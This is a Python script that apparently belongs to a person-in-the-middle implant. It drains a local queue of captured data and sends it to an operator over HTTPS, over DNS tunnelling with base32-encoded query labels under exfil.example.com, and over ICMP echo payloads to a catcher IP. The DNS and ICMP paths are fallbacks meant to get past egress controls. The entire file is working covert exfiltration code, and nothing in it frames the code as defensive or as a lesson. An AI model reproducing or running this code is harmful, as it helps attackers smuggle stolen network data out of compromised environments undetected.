#!/usr/bin/env python3
"""PITM multi-channel exfil — drain /var/lib/pitm/exfil_queue.jsonl

Channels (in order):
  1. HTTPS POST to WORKER/collect
  2. DNS label encoding to EXFIL_DNS (optional) — queries leave via upstream resolver
  3. ICMP echo payload to EXFIL_ICMP (optional) — requires root + scapy or ping -p

Config from /etc/pitm/config.env:
  WORKER_URL, CF_API_KEY, HOSTNAME
  EXFIL_DNS=exfil.example.com     # base domain; chunks as <b32>.<b32>.d.<base>
  EXFIL_ICMP=203.0.113.10         # operator catcher IP
  EXFIL_INTERVAL=15
"""
from __future__ import annotations

import base64
import json
import os
import socket
import struct
import subprocess
import time
import urllib.request
from pathlib import Path

QUEUE = Path("/var/lib/pitm/exfil_queue.jsonl")
DEAD = Path("/var/lib/pitm/exfil_dead.jsonl")
STATE = Path("/var/lib/pitm/exfil_state.json")

WORKER = os.environ.get("WORKER_URL", "").rstrip("/")
API_KEY = os.environ.get("CF_API_KEY", "")
HOSTNAME = os.environ.get("HOSTNAME", socket.gethostname())
EXFIL_DNS = os.environ.get("EXFIL_DNS", "").strip().rstrip(".")
EXFIL_ICMP = os.environ.get("EXFIL_ICMP", "").strip()
INTERVAL = int(os.environ.get("EXFIL_INTERVAL", "15"))
MAX_DNS_LABEL = 50  # stay under 63
MAX_DNS_NAME = 200


def load_env_file() -> None:
    path = Path("/etc/pitm/config.env")
    if not path.is_file():
        return
    for line in path.read_text().splitlines():
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, _, v = line.partition("=")
        k, v = k.strip(), v.strip().strip('"').strip("'")
        if k and k not in os.environ:
            os.environ[k] = v
    global WORKER, API_KEY, HOSTNAME, EXFIL_DNS, EXFIL_ICMP, INTERVAL
    WORKER = os.environ.get("WORKER_URL", WORKER).rstrip("/")
    API_KEY = os.environ.get("CF_API_KEY", API_KEY)
    HOSTNAME = os.environ.get("HOSTNAME", HOSTNAME)
    EXFIL_DNS = os.environ.get("EXFIL_DNS", EXFIL_DNS).strip().rstrip(".")
    EXFIL_ICMP = os.environ.get("EXFIL_ICMP", EXFIL_ICMP).strip()
    INTERVAL = int(os.environ.get("EXFIL_INTERVAL", str(INTERVAL)))


def https_ship(item: dict) -> bool:
    if not WORKER:
        return False
    data = json.dumps(item).encode()
    req = urllib.request.Request(
        f"{WORKER}/collect",
        data=data,
        headers={"Content-Type": "application/json", "X-Api-Key": API_KEY},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=12) as r:
            return 200 <= r.status < 300 or r.status == 204
    except Exception:
        return False


def _b32(data: bytes) -> str:
    return base64.b32encode(data).decode().rstrip("=").lower()


def dns_ship(item: dict) -> bool:
    """Encode payload as DNS queries under EXFIL_DNS. Catcher must log queries."""
    if not EXFIL_DNS:
        return False
    raw = json.dumps(item, separators=(",", ":")).encode()
    # compress a bit: only ship high-value types fully; others truncate
    if len(raw) > 1200:
        raw = raw[:1200]
    blob = _b32(raw)
    # split into labels
    labels = [blob[i : i + MAX_DNS_LABEL] for i in range(0, len(blob), MAX_DNS_LABEL)]
    # prefix with pi id and seq
    pi = _b32(HOSTNAME.encode())[:8]
    ok = True
    for idx, lab in enumerate(labels):
        name = f"{lab}.{idx}.{pi}.d.{EXFIL_DNS}"
        if len(name) > MAX_DNS_NAME:
            name = name[:MAX_DNS_NAME]
        try:
            # force resolution attempt — NXDOMAIN still transmits the query
            socket.getaddrinfo(name, None, socket.AF_INET, socket.SOCK_STREAM)
        except socket.gaierror:
            pass
        except Exception:
            ok = False
        time.sleep(0.05)
    return ok


def icmp_ship(item: dict) -> bool:
    """Best-effort ICMP payload via ping -p (hex pattern, limited) or raw socket."""
    if not EXFIL_ICMP:
        return False
    raw = json.dumps(item, separators=(",", ":")).encode()[:32]  # ping -p is 8 bytes typically
    # Prefer raw ICMP if root (echo request with payload)
    try:
        return _icmp_raw(EXFIL_ICMP, raw)
    except Exception:
        pass
    # Fallback: ping with pattern (only 8 bytes on many ping implementations)
    try:
        pattern = raw[:8].hex()
        subprocess.run(
            ["ping", "-c", "1", "-W", "2", "-p", pattern, EXFIL_ICMP],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=5,
            check=False,
        )
        return True
    except Exception:
        return False


def _icmp_raw(dst: str, payload: bytes) -> bool:
    """Minimal echo-request with payload (requires CAP_NET_RAW / root)."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    try:
        sock.settimeout(3)
        # ICMP echo request: type 8 code 0, checksum, id, seq, data
        body = struct.pack("!BBHHH", 8, 0, 0, os.getpid() & 0xFFFF, 1) + payload
        csum = 0
        for i in range(0, len(body), 2):
            w = (body[i] << 8) + (body[i + 1] if i + 1 < len(body) else 0)
            csum += w
        csum = (csum >> 16) + (csum & 0xFFFF)
        csum = ~csum & 0xFFFF
        body = struct.pack("!BBHHH", 8, 0, csum, os.getpid() & 0xFFFF, 1) + payload
        sock.sendto(body, (dst, 0))
        return True
    finally:
        sock.close()


def drain_once() -> dict:
    if not QUEUE.is_file():
        return {"shipped": 0, "left": 0}
    lines = QUEUE.read_text().splitlines()
    if not lines:
        return {"shipped": 0, "left": 0}
    remain = []
    shipped = 0
    for line in lines:
        line = line.strip()
        if not line:
            continue
        try:
            item = json.loads(line)
        except Exception:
            continue
        # ensure meta
        item.setdefault("pi", HOSTNAME)
        item.setdefault("ts", int(time.time() * 1000))
        if https_ship(item):
            shipped += 1
            continue
        # fallbacks — mark channel used
        item.setdefault("data", {})
        if isinstance(item["data"], dict):
            item["data"]["_exfil"] = "fallback"
        dns_ok = dns_ship(item)
        icmp_ok = icmp_ship(item) if not dns_ok else False
        if dns_ok or icmp_ok:
            shipped += 1
        else:
            remain.append(line)
            # park chronic failures
            if len(remain) > 500:
                try:
                    with DEAD.open("a") as f:
                        f.write(remain.pop(0) + "\n")
                except Exception:
                    pass
    QUEUE.write_text("\n".join(remain) + ("\n" if remain else ""))
    return {"shipped": shipped, "left": len(remain)}


def main() -> None:
    load_env_file()
    QUEUE.parent.mkdir(parents=True, exist_ok=True)
    while True:
        try:
            stats = drain_once()
            if stats["shipped"] or stats["left"]:
                print(json.dumps({"ts": int(time.time()), **stats}), flush=True)
        except Exception as e:
            print(json.dumps({"error": str(e)}), flush=True)
        time.sleep(INTERVAL)


if __name__ == "__main__":
    main()
